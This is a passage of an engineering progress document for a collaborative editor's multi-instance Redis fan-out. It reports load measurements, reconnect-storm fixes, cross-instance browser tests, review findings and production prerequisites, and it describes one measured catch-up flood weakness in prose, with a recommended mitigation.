   update (not only bytes), or validate large updates off the event loop. Not changed in M5.
2. **Ed25519 signing ≈ 270 messages/s per backend instance.** The cost is the JDK's Ed25519
   itself: re-creating the `Signature` per call costs < 3 %. A quiet machine signs ≈ 750/s;
   under CPU contention it fell to ≈ 234/s. The publisher's single worker (sign, then publish)
   drains ≈ 300 events/s, so a burst of 3 000 per-user revocations takes ≈ 10 s to leave the
   backend (queue capacity 10 000, nothing dropped). Workspace- and document-scope events are
   one message each. **Recommendation:** if bulk per-user revocation matters, sign on several
   threads (no dependency) before considering another provider (a dependency, needs approval).
3. **Silent subscription loss delaying peers.** Closed in M4 (≈ 4.7 s); in this baseline a 15 s
   outage converged 1.3 s after Redis returned, and a killed instance's peers had everything in
   74 ms.
4. **Catch-up budgets exhausted by excessive requests: confirmed.** A holder of the fan-out key
   publishing signed `SYNC_REQUEST`s (empty state vector, the costliest answer):

   | Flood | Honest first syncs answered | Responder CPU while flooded |
   |---|---|---|
   | none | 8/8 (p50 77 ms) | 5 % |
   | 200/s, one sender id | 8/8 | 2 % |
   | 200/s, 64 sender ids | **0/8** (initial-sync timeouts 8/8) | 10.5 % |
   | 1 000/s, 64 sender ids | **0/8** | 10.9 % |

   The per-sender budget is bypassed by inventing sender ids, and the per-room reply budget
   (128) is then spent on the attacker. The cost to the responder stays small (≤ 11 % CPU, no
   loop stall). The honest instance does not fail: its first sync times out after 1 s and it
   serves the database state (M4 reports `catching-up` for an unanswered catch-up while peers
   hold the document; health was not sampled in this scenario). Edits still unstored on
   the other instance reach it with the next anti-entropy round or the next stored change (M4
   reconciliation). Only a holder of the fan-out key can do this (an insider or a compromised
   instance), which the threat model already treats as able to corrupt documents.
   **Recommendation:** answer only sender ids introduced by a heartbeat, and give newly
   introduced peers priority over the rest of the budget.

### 19.4 Reading these numbers

- **Harness-bound results.** In "50 editors + 150 readers" the harness's own event loop was
  92 % busy (loop delay p99 463 ms) while the two instances were 11 % busy: the latencies there
  are the harness's. One client process cannot measure that scenario; several load processes
  could. The 1 000-document run kept the harness at 16 %.
- **A harness defect found and fixed during M5.** The first full runs had no revocation
  heartbeat, so collab trusted no write lease. Every write more than 3 s after a check waited
  for an authorization from the fake backend, which shares the harness process, so latencies
  were inflated. At 2 000 connections per instance those checks took more than 5 s, and the
  server closed 278 sessions with `4503 unavailable` (fail-closed, as designed: the refused
  edits were never acknowledged). All figures above are from runs with the heartbeat, as in
  production.
- **What is not measured.**
  - The backend's CPU and memory under collaboration load: the fake backend stands in for it.
    Only signing was measured.
  - The web client's reconnect backoff (the harness reconnects at once), so the §5.2 "95 %
    reconnected within 10 s" target is not measured end to end.
  - Periodic re-checks were off in the 1 000-document run (thousands of authorizations a
    minute to the in-process fake backend).
  - Collab runs through `tsx` with `NODE_ENV=test`, not the built output: memory includes the
    loader.
- **Variance.** This laptop's figures moved 2–3× with background load (signing: 750/s quiet,
  234/s under load). Compare runs on the same machine only, and repeat before acting.

### 19.5 Against the §5.2 targets, and decisions for the owner

| §5.2 target | Measured here | Verdict (local) |
|---|---|---|
| 50 editors + 150 readers on one document, 2 instances | runs and converges; latencies harness-bound | **not measurable** with one harness process |
| 1 000 documents, 2 000 connections per instance | done: 241 MiB, 26 % CPU | met |
| Propagation same instance p95 < 100 ms; across p95 < 250, p99 < 500 ms | 6 ms; 8–11 ms p95, 23–50 ms p99 (210 ms p99 at 1 000 documents) | met |
| Acknowledgement p95 < 2.5 s | 0.57–2.15 s (2.7 s in the harness-bound run) | met except the harness-bound run |
| Reconnection after an instance dies | moved and current in < 0.1 s, nothing lost (without client backoff) | partly measured |
| Recovery after Redis returns < 5 s | 1.3 s | met |
| CPU < 70 % of a core per instance | ≤ 26 % | met |
| RSS < 512 MB at 1 000 documents | 241 MiB | met |
| Redis CPU < 50 % | ≤ 3.6 % | met |
| Rows per change ≤ instances | 0.11–0.56 (2.0 at 1 000 docs, 2 instances) | met |

Decisions requested (nothing implemented):

- **D-M5-1:** validation time is not bounded by the 1 MiB byte limit (≈ 600 ms for dense
  structure). Bound items per update, validate off the event loop, or accept.
- **D-M5-2:** catch-up replies only to introduced senders, new peers first (§19.3 item 4).
- **D-M5-3:** revocation signing on more than one thread if bulk per-user revocation must
  leave the backend faster than ≈ 300 events/s.
- **D-M5-4:** confirm or revise the §5.2 targets from this baseline; a multi-process harness is
  needed before the 200-client document target can be judged.

### 19.6 Independent review of M5 and fixes

A read-only reviewer reported 19 items. The ones that made figures wrong (all fixed, and the
baseline re-run afterwards):

1. **High:** the large-update wait compared empty texts, so it reported ≈ 0 ms. Fixed: it waits
   for state-vector equality, on a fresh pair of instances per shape.
2. **High:** "converged after kill" included the rest of the writing period. Fixed: a marker per
   document after the kill. Clients now move in parallel and are matched by exact URL.
3. **High:** event-loop delay never reset and was read as one lifetime figure. Fixed: per-read
   windows, utilization added, idle floor documented. Per-shape figures come from fresh
   instances.
4. **High:** the full profile ran with the test timings (debounce 50 ms, remote store 0 ms).
   Fixed: production timings, and counters are read only after the remote store delay.
5. **Medium:** the 15 ms timer granularity inflated presence and large-update waits. Fixed:
   event-loop-turn polling for those measurements.
6. **Medium:** missing samples went unnoticed and harness load was invisible. Fixed: expected
   and missing counts; harness loop delay and utilization reported.
7. **Medium:** in-process mode reported process-wide figures per instance. Fixed: marked
   `sharedProcess`.
8. **Medium:** catch-up flood CPU was diluted by idle time. Fixed: measured only while the
   flood runs; the other instance's replies reported.
9. **Medium:** the Java timer lookup was ambiguous (published or failed). Fixed: the
   `outcome=published` tag, and assertions that every event was sent and none dropped.
10. **Low/medium:** the cold signing figure depended on test order. Fixed: `@Order`.
11. **Low:** rates, footprint naming, counters read while seeds were in flight. Fixed: rate over
    the writing time, `footprintBytesPerEdit`, seeds settle first.
12. **Low:** percentile rank one too high. Fixed: nearest rank.
13. **Low:** negative delivery lag showed as max 0. Fixed.
14. **Low:** the deadline was reported as a figure. Fixed: `converged` flags.
15. **Low:** test quality. Fixed: the smoke test checks missing samples, that the outage really
    happened, and storm completeness.
16. **Low:** comments and process-mode notes. Fixed or recorded in §19.4.

Not changed:
- `/metrics` stays unauthenticated on the collab port, as before M5. It now also shows process
  figures.
- Percentile windows of 2 048 samples (documented).
- The reviewer's claim that the fake backend's call list counts more than authorizations: it
  counts authorizations only.

Found while running (fixed in the harness, §19.4): the missing revocation heartbeat. Also,
Windows refused a process start once (exit 0xC0000142); the harness now retries it and says so.

### 19.7 Results (2026-12-17)

- Collab unit: 395/395 (22 files). New: `test/stats.test.ts` (8 tests), and assertions on the
  fan-out samples in `test/fanout/fanout.test.ts`.
- Integration: 135/135 (13 files, real Postgres and Redis), including the new
  `test/integration/load-smoke.test.ts`.
- Fan-out coverage gate: 100 % (1600/1600 statements, 884/884 branches, 265/265 functions,
  1354/1354 lines).
- Mutation checks (M5's production changes): 15 mutants, all killed.
  - 11 in `src/stats.ts`: one survivor of the first run (the last slot of a full buffer never
    used) was killed by a new test.
  - 3 on the fan-out sampling lines.
  - 1 on the persistence sample.
- Typecheck, ESLint and Prettier clean.
- Full load profile: every scenario converged, with no missing sample (§19.2). The results JSON
  stays local (`load/results/`, ignored).
- Backend `./mvnw -B -ntp verify`: 477 tests, 0 failures. The measurement class is not matched by
  Surefire's default patterns and is gated by `-Dsyncspace.measure=true`; run by name it passes 3/3.

## 20. M6 as implemented: reconnect storms and the watchdog (2026-12-17, DRAFT until reviewed)

Branch `phase-5-m6-m8`. Plan §8 M6: an instance dying must not cause a retry storm, the §5.2
reconnect targets must be met, and the PROGRESS medium item (a slow authorization dropped the
session every ~16 s) must be closed. The M4 watchdog (§18) was reviewed first and kept; M6 adds
to it only where a measurement or a test showed a fault. No dependency, migration or
infrastructure change.

### 20.1 What was measured before changing anything

On the unchanged code (full profile, one laptop):

- **Redis recovery** (4 instances, 100 documents, 400 clients, 15 s outage): every instance
  came back within 75 ms of the others (deterministic ioredis backoff), one resubscribe each,
  converged 2.9 s after Redis returned, nothing missing. Synchronised, but harmless at this size.
- **Instance killed at load, clients reconnecting at once** (1 000 clients on the victim, 3
  instances): p95 resynced 32.2 s; only **79.8 % within 10 s** (target 95 %); 202 failed
  handshakes; authorize peak 227 per 100 ms. **The §5.2 target was missed.**
- **The same with the client's jittered first retry** (below): p95 6.7 s, 100 % within 10 s,
  no failed handshake, authorize peak 163 per 100 ms.
- The harness itself had a bug: it reported every edit of both kill runs as missing from the
  database. Each marker embedded the client's Yjs client id, and the check read that id again
  afterwards; a debug run showed the markers stored but with ids that no longer matched the ones
  read back (the cause of the change was not pursued). Fixed: each client's marker is a fixed
  string kept from when it was typed; after the fix, 0 missing.

So the web client's reconnect policy decides whether the target is met; the server side needed
only safeguards, and a per-instance cold-load limit was **not** needed (plan: "proposed after
measurement").

### 20.2 What changed

**Web client** (`apps/web/src/lib/collab/session.ts`, shared `reconnectDelayMs`):

1. Every reconnect waits the provider's 1 s plus `reconnectDelayMs(failures)`: full jitter over
   [0, 2 s] the first time, then the upper half of `min(30 s, 2 s·2ⁿ)` after each failed
   handshake in a row; reset by a completed sync.
2. The 15 s handshake deadline restarts on authentication (progress): authorizing and loading
   each get their own 15 s. (Authorization is bounded at 5 s server-side.)
3. `unavailable` (the server couldn't decide: backend slow or down) is retried on the same
   socket after the same growing, jittered delay, with `provider.authenticate()` (token, then
   the sync step). Before M6 the page waited for the 15 s deadline and reconnected 1 s later, in
   step with every other page refused at the same moment: the PROGRESS medium item.
4. The deadline pauses while such a retry is pending; the retry is cancelled when the socket
   drops or a new one opens.
5. Coming back online connects after a random part of the 2 s spread, not the backoff.
6. Review fix, also for the existing re-authentication after `unauthenticated`/`token-expired`:
   both retries now call `authenticate()`. The server's per-document close drops the document
   and the provider clears its pending updates, so a token alone authenticated the page but
   never synced it again; the page waited for the deadline.

A socket that never received a message is retried by the provider's own connect loop with its
jittered exponential backoff (`jitter: true`, at most 30 s); the delay above applies to the next
`connect()`.

**Collab fan-out** (`apps/collab/src/fanout/`):

1. **Jittered bus backoff.** ioredis's reconnect delay uses equal jitter: the upper half of
   `min(2 s, 100 ms·2ⁿ)` (`busRetryDelayMs`). The resubscribe retry does too, keeping M4's 5 s
   cap (`jitteredBackoffMs`). Instances that lost Redis together no longer return within
   milliseconds of each other. The reconnect cap was 5 s at first; measured, the last of four
   instances then waited up to ≈ 5 s after Redis returned, and convergence missed 5 s in 3 of 4
   runs (5.5–9.1 s). At 2 s: reconnected 0.3–1.8 s after Redis returned (§20.5).
2. **The publisher back after the subscriber.** With jitter, an instance's two Redis connections
   return at different moments, and two faults followed, both found by tests:
   - the bus announced `ready` when the subscriber returned, so the fan-out's catch-up requests
     went through a publisher still down and were lost until the next heartbeat (up to 5 s; the
     M2d test "recovery runs when Redis is back" failed 2 runs in 5). `ready` is now announced
     once the subscriber is back **and** the publisher is up, whichever comes last; a
     deterministic test brings the subscriber back first (per-connection retry delays, a test
     option);
   - a publish failing while the publisher was down armed an echo wait that was overdue by the
     time it came back, and the watchdog reset a bus that had just recovered (the four-instance
     integration test: three resubscribes instead of one). A publish that fails while the bus was
     or went down no longer leaves its own echo wait armed. A publish failing while the bus looks
     up still does (the M4 blackhole case). This still matters when the publisher drops alone.
3. **Held-over catch-up replies.** A reply over a document's budget (8 a second, twice the
   document limit in bytes) was dropped. The requester clears its catch-up at the first reply from
   any peer, so it never asked again, and the two instances stayed apart until anti-entropy
   (60 s) while both reported `ok`. Found by the flapping test. Such replies now wait for the end
   of the budget window. Per requester and kind the latest state vector wins, at most 32 per
   document; more are dropped, as all were before. They are copied out of the received message,
   skipped for a quarantined or departed peer, dropped when the document closes, and counted once
   (`syncRepliesPostponed`). The budget itself is unchanged: no more replies or bytes a second
   than before.
4. **Clock recovery.** A peer whose messages are refused as stale (clocks more than
   `COLLAB_FANOUT_MAX_SKEW_MS` apart) loses everything it sends meanwhile. When it is accepted
   again, every open document catches up at the next tick (`clockRecoveries`) instead of waiting
   for anti-entropy. Only a stale message with a seq newer than any accepted from a sender the
   replay guard knows counts. A replayed recording is also stale but can't carry a newer seq
   without the key, so replaying old messages cannot trigger catch-ups (review fix). The set is
   bounded by the replay guard and pruned with it, and by departures. A jump of 10 minutes or
   more makes the jumped side forget its peers (the replay guard's idle window), so only the
   other side recovers; its catch-up is two-way and repairs both.

### 20.3 Independent adversarial review (M6) and fixes

A read-only reviewer reported 14 items (1 high, 2 medium, 1 medium-high, 10 low or test
quality):

1. **High:** the `unavailable` retry sent only the token, so the page authenticated but never
   synced. Fixed: `authenticate()` in both retries (§20.2 web item 6), with tests that the sync
   step follows.
2. **Medium:** a pending retry outlived its socket, hid a hung new socket from the deadline and
   sent a second token. Fixed: cancelled on drop and on open.
3. **Medium-high:** a replayed old message, needing no key, could make every instance catch up
   every document once per heartbeat. Fixed: only a newer seq of a known sender counts.
4. **Low-medium:** stale senders never expired. Fixed: pruned with the replay guard and on
   leaving.
5. **Low:** comments claimed the delay applied to never-opened sockets. Corrected.
6. **Low:** coming back online waited the full backoff. Fixed.
7. **Low:** the echo-wait cleanup checked the bus only after the failure. Fixed: before and
   after; the outdated comment was corrected.
8. **Low:** held-over replies could be counted twice, re-sent to quarantined peers, and kept
   the whole received message. Fixed.
9. to 12. **Test quality:** the "latest wins" test used a new sender; the dead-instance
   integration test measures its own waits (renamed: it tests the server under the client's
   policy; the policy itself is tested in `session.test.ts`); the clock test checked a counter
   only; measurement lines were printed with `console.log`. All fixed.
13. **Suspected:** the reply timer firing early. It happened (one coverage run counted a reply
    twice) and is fixed by item 8: an early timer finds the budget spent and holds the replies
    again, uncounted.
14. **Not changed (documented):** a fan-out key holder flooding catch-up requests fills the
    32 held-over slots, so honest replies over the budget are dropped as before M6. Holding over
    adds no protection there (finding D-M5-2 stands).

### 20.4 Residual risks and limits

- A forward clock jump of 10 minutes or more on one instance: only its peers recover (above).
  Clocks must still be kept by NTP (§18.4); M6 shortens the repair, it does not make skew safe.
- The client policy is the reconnect-storm defence. A client that ignores it (an old tab built
  before M6, or a hostile client) reconnects at once; the server's 5 s authorize timeout and the
  backend's own limits bound the damage, as before.
- A held-over reply is answered against the requester's old state vector; the diff may be larger
  than needed, never wrong.
- The resubscribe jitter is checked by `jitteredBackoffMs`'s unit tests and the measurements,
  not by a test of the resubscribe loop's timing.

### 20.5 Measurements (full profile, one Windows laptop, 2026-12-17)

These are local figures from one machine that was also running other desktop applications
(≈ 45 % CPU of its own at times); they are not production capacity. Each comparison below was
run back to back, under the same conditions.

**Redis recovery** (4 instances, 100 documents, 400 clients, ≈ 15.5 s outage, edits throughout),
main's fan-out source and M6's interleaved, three runs each:

| | main | M6 |
|---|---|---|
| reconnected after Redis returned | 1.3–4.2 s (all instances together) | 0.3–1.8 s (spread) |
| a marker typed after the restore, on every client | 5.5, 4.2, 4.2 s | 4.1, 4.5, 5.0 s |
| last instance healthy (`ok`) | 9.7–11.3 s | 6.7–8.2 s |
| resubscribes per instance; false alarms after recovery | 1; 0 | 1; 0 |
| converged; missing from the database | yes; 0 | yes; 0 |

The §5.2 "converged within 5 s" target is borderline at this size on this laptop, for main and M6
alike; earlier main runs of 1.3–2.9 s (M5) partly reflected a fixed outage length that happened
to end just before main's synchronised retry. M6 changes reconnect and health, not convergence.

The interleaved runs above predate the last fix (`ready` once both connections are up). Final
code, three more runs: markers everywhere 4.8, 8.7 and 4.3 s; reconnected 0.2–4.5 s; last
instance healthy 5.4, 15.4 and 10.2 s; one resubscribe each, no false alarm, nothing missing. In
the 8.7 s run the harness saw all four instances recover at the same 3.26 s, a sign that its own
polling stalled (the machine was busy); the spread of these figures is the machine's as much as
the code's. **The 5 s convergence target is not demonstrated on this laptop at 4 × 100
documents** (for main either); it needs production-like hardware to judge.

**An instance killed at load** (3 instances; 1 000 clients on the victim, 2 per document, plus
one watcher per document on a survivor; each client types, then the victim is killed):

| | at once (no policy) | web client policy |
|---|---|---|
| first run, unchanged code (opening 17 s) | 79.8 % within 10 s, p95 32.2 s, 202 refusals | 100 % within 10 s, p95 6.7 s, 0 refusals |
| A/B, quiet machine (opening 14 s): main / M6 | — | 100 % / 100 % within 10 s, p95 5.86 / 5.87 s, 0 / 0 refusals |
| final code, busy machine (opening 23 s) | 77.5 % within 10 s, p95 11.3 s, 232 refusals | 69.5 % within 10 s, p95 11.8 s, 36 refusals |

In every run 100 % resynced within 35 s and nothing was missing from the database. With the
machine busy, the survivors were CPU-bound (86–91 % CPU, event-loop utilisation 0.86–0.96):
spreading reconnects cannot help a saturated server, and the extra 1–3 s of the client's wait then
shows. The harness counts a refused (`unavailable`) handshake as a failure and retries it at once
(no policy) or after the client's delay; before the M6 harness fix a refusal waited a 30 s
timeout, which is why the first "at once" run's tail reached 32 s.

Verdict: the 10 s / 95 % reconnect target is met on this machine when it isn't otherwise loaded,
with the web client's policy, and missed when it is. The 35 s / 100 % and zero-loss targets were
met in every run. A per-instance cold-load limit was not added: the server was CPU-bound, not
herded, when the target was missed. Production capacity needs measuring on production-like
machines (Phase 10/11).

### 20.6 Results (2026-12-17)

- Collab unit: 408/408 (23 files). New: `test/fanout/storms.test.ts` (9: jittered delays and
  their spread, thirty bus losses under a Redis-like and a tampering carrier, the subscriber back
  before the publisher, a publisher dropping during a publish, a wall clock 10 minutes ahead);
  in `test/fanout/fanout.test.ts` 3 (held-over replies, early timers and closing, stale senders);
  in `test/fanout/bus.test.ts` 1 (`ready` once both connections are up). The D5 test now expects
  held-over replies instead of dropped ones (the budget assertions are unchanged).
- Integration: 141/141 (14 files, real Postgres and Redis), including the new
  `test/integration/reconnect-storms.test.ts` (6: four instances losing Redis together, twelve
  random interruptions, a healthy instance staying out of recovery, a 60 s outage, an instance
  killed and restarted four times, clients of a dead instance waiting as the web client does).
- Fan-out coverage gate: 100 % (1680/1680 statements, 929/929 branches, 281/281 functions,
  1424/1424 lines).
- Web unit: 282/282 (43 files; `session.test.ts` 27, 9 new). Shared: 124/124 (6 new for
  `reconnectDelayMs`).
- Mutation checks: 26 mutants, all killed. Web 9: deadline reset on authentication, failure
  count reset on sync, the `unavailable` retry, `initialDelay` fixed at 0, token without sync in
  either retry (2), no cancel on drop, no cancel on open, online keeps the backoff. Collab 17: the
  echo-wait drop and its two one-sided variants (3), stale only with a newer seq, catch-up on
  recovery, hold-over instead of drop, counted once, quarantined peers, departed peers, the
  close path, leaving and pruning stale senders (2), deleting re-held replies, bus jitter,
  backoff jitter, `ready` with the publisher down. Two first survivors led to a new test (the
  publisher back during a failure) and to removing a redundant check (early timers).
- Flakiness: the thirty-loss tests passed 20 runs in a row before the review fixes and 3 after;
  the M2d recovery test passed 10/10 after the `ready` fix (it had failed 2 of 5 before it).
- E2E with fresh builds (Edge): `editor`, `collab`, `revocation`, `sessions` and
  `refresh-resilience`, 25/25, including the half-open handshake and server-restart tests.
- Typecheck (collab, web, shared), ESLint and Prettier clean.

## 21. M7 as implemented: browser e2e across instances (2026-12-18, DRAFT until reviewed)

### 21.1 What is tested and how (plan §6)

- **Real stack:** the web app (`next start`), the backend jar, Postgres, Redis, and collab
  processes started by the test itself from the built `apps/collab/dist` (as `pnpm start` runs
  it), with `COLLAB_FANOUT=on` and the development fan-out secret. Playwright's own instance on
  1234 stays as before (fan-out off) for the rest of the suite.
- **Fixture** (`e2e/support/instances.ts`): a `Cluster` of N instances on free ports. Each reaches
  Redis through a `RedisProxy` of the test's own (the collab integration tests' proxy), so a test
  cuts Redis for the collab servers while the backend keeps its own connection.
- **Routing:** `page.routeWebSocket(/ws:\/\/localhost:1234/)` bridges each page's socket, byte for
  byte, to the instance chosen for that page through Node 22's built-in `WebSocket` (no new
  dependency, no application change, no load balancer). When that instance is down, the next live
  one takes the socket (a load balancer's failover). `hold()`/`release()` keep new sockets
  waiting (a slow load balancer), so a test decides when a page that lost its server gets a new
  one, instead of the client's reconnect jitter deciding. `move()` drops a page's connection
  while its server stays up and sends the reconnect elsewhere.
- **Different processes, verified:** every live instance's fan-out reports the others as peers
  (`/health`), process ids differ, each instance's `/metrics` shows exactly its own pages'
  connections, and the bridge records which instance each socket went to. A control run with
  both pages pinned to one instance fails on the connection count.
- **Synchronization:** every wait polls a condition (`expect.poll`, locator assertions, the raw
  client's `waitPresence`). There are no fixed sleeps. Negative checks follow a positive barrier:
  "nothing crossed during the outage" is checked after both sides showed "Saved"; "the hijack was
  refused" after Eve's own later update reached the watcher.
- **Editor text:** compared as paragraphs with other people's caret labels removed. A remote
  caret's name label is part of the editor's DOM, so `toHaveText` on the whole body included it.

### 21.2 Specs (`e2e/tests/multi-instance.spec.ts`, 7)

| Test | Covers |
|---|---|
| Two people on different instances | presence and labelled carets both ways; simultaneous typing converges; "Saved" on both; the same paragraphs read back from each instance; fan-out messages received |
| An instance killed mid-session | crash (`SIGKILL`); the page shows "Reconnecting" while held; typing meanwhile; it moves to the live instance and saves; the other person sees it once; the instance restarts as a new process; a page opened on it loads everything; reload shows each edit once |
| A dropped connection back on the other instance | network drop while the server stays up; reconnect elsewhere; one presence and one caret for that person on both instances (the same user reclaims their Yjs client id); the old instance lets go (0 connections); edits before, during and after kept once |
| Redis down while both edit | both instances report `bus-down`; each keeps saving its own user's edits ("Saved" is honest: Postgres is up); nothing crosses; on recovery both report `ok`, both pages and both instances converge; a reload agrees |
| Permission changes and revocation across instances | private page, EDIT then VIEW granted by the owner on another instance: read-only at once, and the server refuses a raw write; removal from the workspace closes the page and clears the presence; a fresh raw connection is denied |
| Switching pages | moving to another page removes the presence and caret from the first on the other instance; the first page is unloaded there; they meet again on the second page |
| No access, no impersonation, no forged messages | a member without a grant, an outsider and a token with a broken signature are refused on the other instance; presence claiming another user's id is stamped with the sender's own; taking over or removing another instance's user's presence entry is refused (`awarenessDropped` counted); a fan-out message published straight into Redis, signed with an unknown key or with the right key but altered, reaches both instances and is refused by both (`unknown-key`, `bad-mac`); the document is unchanged |

### 21.3 Review (adversarial, before the full run)

1. **Flaky kill test (fixed):** the client's first reconnect has full jitter over [0, 2 s]. It
   could reconnect and save before the "not saved" assertion, so "typed while it was down" might
   not have been typed while down. Fixed with `hold()`: the test releases the reconnect.
2. **Leaked browser contexts (fixed):** pages of a finished test kept reconnecting against a
   stopped cluster. The cluster now owns its pages' contexts and closes them first in `stop()`.
3. **Orphan processes (fixed):** a runner dying before cleanup left collab processes behind. An
   exit hook now kills every process a test started.
4. **Presence takeover across instances not covered (added):** the hijack and removal attempt,
   with a barrier, and the drop counter.
5. **No disconnect-without-crash case (added):** the `move()` test.
6. **Wrong test premise (fixed in the test):** a page grant of VIEW does not narrow a workspace
   EDITOR on a page the whole workspace sees (workspace access applies). The test uses a private
   page, as the existing single-instance specs do.
7. **Mutation controls:**
   - both pages pinned to one instance: fails on the connection count;
   - `presenceClaimGuard`'s drop disabled in `dist`: fails (Olivia's entry is taken over);
     `dist` rebuilt afterwards.

### 21.4 Limits

- **Routing:** the bridge stands in for a load balancer. Real sticky or non-sticky balancing
  (decision register #6, optional) is not exercised.
- **Real CI not run:** M7's acceptance asks for green in CI. CI runs on PRs and `main`, and
  nothing is pushed, so this is not verified. CI needs no workflow change: it builds
  `apps/collab` and runs Redis on 6379 already. The suite grows from 72 tests to 79. The full
  local run with the first six new specs (78 tests) took 18.5 min; the seventh adds about 30 s. **Risk:** the e2e job's 30-minute timeout also covers the builds and the collab
  integration tests. Raising it is a CI change for the owner.
- **Crashes only:** the e2e instances are always ended hard. On Windows even SIGTERM is forced.
  Graceful restarts (`INSTANCE_LEAVING`, final store) are tested in process by the collab
  integration tests (M4), not in browsers.

### 21.5 Results (2026-12-18, Edge, fresh builds of collab and web)

- Full Playwright suite: 78/78 in 18.5 min (every spec, including the first six multi-instance
  tests; the new tests took 17–37 s each).
- `multi-instance.spec.ts` after the review: 7/7, then 21/21 with `--repeat-each=3` (8.8 min).
- Controls: both of §21.3 item 7 failed as they should.
- e2e typecheck, ESLint and Prettier clean. No collab process or port was left behind after any
  run.

## 22. M8: Phase 5 QA and gate (2026-12-18, DRAFT until reviewed)

M8 changes no behaviour. It reruns every suite on the final code, reviews what the phase changed,
and brings the architecture, README and database documents up to date. **The Phase 5 gate does
not close:** Scenarios B, F and G remain undefined (§22.4). Local results are not a claim of
production readiness (§22.5).

### 22.1 Full regression (2026-12-18, branch `phase-5-m6-m8`, one Windows laptop)

| Suite | Result |
|---|---|
| Backend `./mvnw -B -ntp verify` | 477/477, BUILD SUCCESS (23 min 38 s) |
| Collab unit | 408/408 (23 files); first run 406/408, see §22.2 |
| Collab integration (real Postgres and Redis, processes killed) | 141/141 (14 files, 652 s) |
| Fan-out coverage gate | 100 % (1680/1680 statements, 929/929 branches, 281/281 functions, 1424/1424 lines) |
| Web unit | 282/282 (43 files) |
| Shared | 124/124 (7 files) |
| Browser e2e, full suite (Edge, fresh builds) | 79/79 in 26.3 min (busy machine; 18.5 min for 78 in M7) |
| Load harness, smoke profile (16 scenarios) | exit 0; every converging scenario converged, 0 missing, 0 unacknowledged, 0 missing from the database |
| Typecheck (collab, web, shared, e2e), ESLint, Prettier | clean |
| `pnpm install --frozen-lockfile --offline` | lockfile consistent |

**Load smoke figures** (20 clients per kill test, local; spec §19.4 on reading them):
- **Instance killed:** 100 % resynced within 10 s, both immediately (p95 130 ms) and under the
  client reconnect policy (p95 2.9 s, authorize peak 4 per 100 ms). 100 % within 35 s.
- **Redis outage:** converged 929 ms after the restore.
- **Redis recovery:** propagation p95 3.4 s, max 4.5 s; converged.
- **Catch-up flood from 64 invented sender ids:** 0/8 honest first syncs answered. This is
  unchanged from the M5 baseline (§19.3 item 4) and awaits decision D-M5-2.

### 22.2 Fault found by the regression, and fixed

The M6 thirty-loss storm tests failed once (both carriers) with `resubscribes` one above
`busLost`, on a machine busy with the backend build. A diagnostic run reproduced it under
parallel load. Each failure coincided with one per-document watchdog reset: a document's echo
came back later than the test's 150 ms watchdog (3 heartbeats of 50 ms), and the instance
resubscribed once more, as designed. That is a false alarm at the test's compressed timescale.
Production's watchdog is 3 s, and the configuration refuses less than 1 s.

**Fix (test only):** that test now uses `watchdogMs: 1000`, the production minimum. The strict
assertion `resubscribes ≤ busLost` is kept, rather than loosened to include watchdog resets.
Twelve parallel stressed runs then passed with no watchdog reset, and the full collab suite and
coverage gate passed. No product code changed.

### 22.3 Review

- **Dependencies and lockfile:** over the whole phase, one dev dependency
  (`@vitest/coverage-v8`, for the approved coverage gate) and `@hocuspocus/server` pinned to
  `~4.10.0`. No runtime dependency added. M6–M8 change neither.
  - `pnpm audit --prod`: 4 advisories (2 high, 2 moderate), all in the copy of `postcss` that
    Next bundles for its build-time CSS processing (`apps/web > next > postcss`), not in Phase 5
    code.
  - Fixing it needs a Next upgrade or an override: a dependency decision for the owner.
- **Migrations:** none in Phase 5 (V11 is still the latest). DATABASE.md records it.
- **CI:** Phase 5 added a Redis service and the coverage gate to the JS job, and updated the
  action versions (M0). M7 needs no workflow change. Risk: the e2e job's 30-minute timeout
  against a suite now taking 18–26 minutes locally, plus the builds and the integration tests.
- **Configuration:** every fan-out variable is validated at startup with ranges, and its errors
  never echo secret values. Production refuses a missing fan-out secret, the development
  secret, the service token reused as the secret, and missing or development revocation keys.
  The README lists the variables.
- **Secrets and logging:**
  - no private key is committed; the development revocation key is derived from a published
    label and refused in production (M2r design);
  - secrets live in `KeyObject`s and print as key ids;
  - the tests that capture logs across a key mismatch and configuration errors find no secret;
  - payload content is never logged.
- **Timers and leaks:** every fan-out timer is `unref`'d and cleared on `stop()` or on closing
  a room (M6's per-room reply timer included); the resubscribe loop ends on stop. The web
  session clears its timers on stop and destroy. The e2e fixture kills its processes on exit.
- **Redis ACLs, NTP, keys:** see §22.5. Required by the decisions, documented, **neither
  provisioned nor tested here.**
- **Known bottlenecks** (§19.5, §12.7, §20.4):
  - JDK Ed25519 signing, about 270–750 revocation messages per second per backend (D-M5-3);
  - validation time not bounded by the byte limit, about 600 ms for dense structure (D-M5-1);
  - the catch-up budget bypassed by invented sender ids (D-M5-2);
  - survivors CPU-bound after an instance with 1 000 clients dies on a busy host;
  - one harness process cannot judge the 200-client document target (D-M5-4).

### 22.4 Gate status (ARCHITECTURE §11, plan M8)

| Gate item | Status |
|---|---|
| CRDT convergence across instances: concurrent insert/delete, duplicates, restart | **Met locally:** integration `fanout.test.ts` (concurrent edits and deletions; random delays with duplicated messages; restart while others edit), `resilience.test.ts`, `reconnect-storms.test.ts`; browser `multi-instance.spec.ts` |
| Scenarios B, F, G in two real browser sessions | **Blocked.** Defined nowhere in the repository (searched again in M8). Nothing invented. Needs the original brief, or an owner decision to amend the gate |
| Fan-out default for production | **Owner decision** (plan M8): the code default is `off`; Phase 11 decides instance counts |

### 22.5 What production needs (none of it verified in this repository)

1. **Redis ACLs** (D9, required):
   - only the backend's user may publish on `collab:revocations`;
   - only collab users may publish on `syncspace:collab:fanout:v1:*`;
   - collab users subscribe to both;
   - no other client may publish on either.
2. **NTP** on every backend and collab host. The windows are 30 s (fan-out envelopes), and
   1.5 s back / 1 s forward (revocation heartbeats); `revocation_clock_skew_ms` reports skew.
3. **Keys:**
   - `COLLAB_FANOUT_SECRET`: at least 32 random bytes, the same on every instance, rotated with
     the three-step procedure (§3.4);
   - `SYNCSPACE_REVOCATION_SIGNING_KEY` (backend, Ed25519 PKCS#8) and
     `COLLAB_REVOCATION_VERIFY_KEYS` (collab), rotated with §12.7;
   - all provisioned outside the application and never logged.
4. **Redis TLS** where the network between hosts is not private (D9).
5. **Load balancing:** sticky or not, a reconnect may land on any instance (tested). Health
   checks must treat `catching-up`, `bus-down` and `key-mismatch` as degraded, never as dead.
6. **Capacity:** the measurements are local baselines (§19.4), not production capacity. A
   multi-process load test on production-like hosts belongs to Phase 10/11.
